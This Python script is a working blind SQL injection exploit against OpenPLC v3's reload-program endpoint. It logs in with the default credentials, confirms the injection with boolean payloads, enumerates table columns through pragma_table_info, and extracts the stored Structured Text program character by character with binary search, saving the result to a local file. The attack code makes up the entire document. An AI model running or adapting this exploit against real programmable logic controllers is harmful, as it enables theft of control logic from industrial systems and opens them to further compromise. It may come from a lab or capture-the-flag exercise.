"""
Extract the .st file via blind SQL injection on the reload-program endpoint.
OpenPLC v3 stores programs in SQLite with columns: id, name, file, st_file, date.
The table_id parameter is injectable - returns 200 for valid, 500 for invalid results.

Strategy:
1. Confirm SQL injection
2. Get the length of st_file
3. Binary search each character to extract the full ST source code
"""
import requests
import time
import os
import sys

IP = "192.168.202.179"
PORT = 8080
BASE = f"http://{IP}:{PORT}"

s = requests.Session()
s.post(f"{BASE}/login", data={"username": "openplc", "password": "openplc"}, allow_redirects=True)

def check_injection(payload):
    """Returns True if the injection evaluates to true (200), False if false (500)."""
    url = f"{BASE}/reload-program?table_id={payload}"
    try:
        r = s.get(url, timeout=10)
        return r.status_code == 200
    except:
        return False

# ===== Step 1: Confirm SQL injection =====
print("[1] Confirming SQL injection...")
tests = [
    ("16", True, "valid ID"),
    ("99999", False, "invalid ID"),
    ("16 AND 1=1", True, "always true"),
    ("16 AND 1=2", False, "always false"),
    ("16 AND sqlite_version() IS NOT NULL", True, "SQLite check"),
]

all_pass = True
for payload, expected, desc in tests:
    result = check_injection(payload)
    status = "PASS" if result == expected else "FAIL"
    if status == "FAIL":
        all_pass = False
    print(f"  [{status}] {desc}: table_id={payload} -> {'200' if result else '500'} (expected {'200' if expected else '500'})")

if not all_pass:
    print("\n  SQL injection not confirmed or behaves differently.")
    print("  Trying alternative injection patterns...")
    # Try with quotes
    alt_tests = [
        "16'",
        "16 --",
        "16'; --",
        "16 UNION SELECT 1 --",
        "16) AND 1=1 --",
    ]
    for payload in alt_tests:
        url = f"{BASE}/reload-program?table_id={payload}"
        r = s.get(url, timeout=10)
        print(f"    {payload}: {r.status_code}")

# ===== Step 2: Find the st_file column =====
print("\n[2] Checking for st_file column in programs table...")

# Try different column names
column_tests = [
    ("st_file", "16 AND (SELECT count(*) FROM programs WHERE st_file IS NOT NULL AND id=16) > 0"),
    ("st", "16 AND (SELECT count(*) FROM programs WHERE st IS NOT NULL AND id=16) > 0"),
    ("source", "16 AND (SELECT count(*) FROM programs WHERE source IS NOT NULL AND id=16) > 0"),
    ("code", "16 AND (SELECT count(*) FROM programs WHERE code IS NOT NULL AND id=16) > 0"),
    ("content", "16 AND (SELECT count(*) FROM programs WHERE content IS NOT NULL AND id=16) > 0"),
    ("program", "16 AND (SELECT count(*) FROM programs WHERE program IS NOT NULL AND id=16) > 0"),
    ("data", "16 AND (SELECT count(*) FROM programs WHERE data IS NOT NULL AND id=16) > 0"),
]

st_column = None
for col_name, payload in column_tests:
    result = check_injection(payload)
    print(f"  Column '{col_name}': {'EXISTS' if result else 'not found'}")
    if result:
        st_column = col_name
        break

if not st_column:
    print("  Trying to enumerate columns via pragma...")
    # Try to get column names from the table info
    for i in range(10):
        payload = f"16 AND (SELECT count(*) FROM pragma_table_info('programs')) > {i}"
        result = check_injection(payload)
        if not result:
            print(f"  programs table has {i} columns")
            break
    
    # Extract column names one by one
    print("  Extracting column names...")
    for i in range(6):
        col_name = ""
        for pos in range(1, 30):
            found = False
            for c in range(32, 127):
                payload = f"16 AND (SELECT unicode(substr(name,{pos},1)) FROM pragma_table_info('programs') LIMIT 1 OFFSET {i}) = {c}"
                if check_injection(payload):
                    col_name += chr(c)
                    found = True
                    break
            if not found:
                break
        if col_name:
            print(f"    Column {i}: {col_name}")
            if col_name not in ['id', 'name', 'file', 'date'] and col_name not in ['st_file', 'st', 'source', 'code', 'content', 'program', 'data']:
                st_column = col_name
        else:
            break

if not st_column:
    # Fallback: try 'st_file' which is the most common name in OpenPLC v3
    print("  Defaulting to 'st_file' (most common in OpenPLC v3)")
    st_column = "st_file"

print(f"\n  Using column: {st_column}")

# ===== Step 3: Get the length of the st_file =====
print(f"\n[3] Getting length of {st_column}...")

# Binary search for length
low, high = 0, 100000
while low < high:
    mid = (low + high) // 2
    payload = f"16 AND length({st_column}) > {mid}"
    if check_injection(payload):
        low = mid + 1
    else:
        high = mid

st_length = low
print(f"  Length: {st_length} characters")

if st_length == 0 or st_length > 1000000:
    print("  Length seems invalid, trying alternative approach...")
    # Try with different table/column
    sys.exit(1)

# ===== Step 4: Extract the st_file content =====
print(f"\n[4] Extracting {st_length} characters of {st_column}...")
print(f"  This may take a while (binary search per character)...")

st_content = ""
start_time = time.time()

for pos in range(1, st_length + 1):
    # Binary search for each character
    low, high = 0, 127
    while low < high:
        mid = (low + high) // 2
        payload = f"16 AND unicode(substr({st_column},{pos},1)) > {mid}"
        if check_injection(payload):
            low = mid + 1
        else:
            high = mid
    
    char = chr(low)
    st_content += char
    
    # Progress indicator
    if pos % 100 == 0 or pos == st_length:
        elapsed = time.time() - start_time
        rate = pos / elapsed if elapsed > 0 else 0
        eta = (st_length - pos) / rate if rate > 0 else 0
        print(f"  [{pos}/{st_length}] {pos/st_length*100:.1f}% - {rate:.1f} chars/s - ETA: {eta:.0f}s")
        # Save intermediate results
        os.makedirs("downloads", exist_ok=True)
        with open("downloads/38774.st.partial", "w", encoding="utf-8") as f:
            f.write(st_content)
    
    # Early termination if we hit a null byte or end of string
    if low == 0:
        break

# Save final result
os.makedirs("downloads", exist_ok=True)
filepath = os.path.join("downloads", "38774.st")
with open(filepath, "w", encoding="utf-8") as f:
    f.write(st_content)

elapsed = time.time() - start_time
print(f"\n  Done! Extracted {len(st_content)} characters in {elapsed:.1f}s")
print(f"  Saved to: {filepath}")
print(f"\n  First 500 characters:")
print(st_content[:500])
print(f"\n  Last 200 characters:")
print(st_content[-200:] if len(st_content) > 200 else st_content)

print("\nDone!")
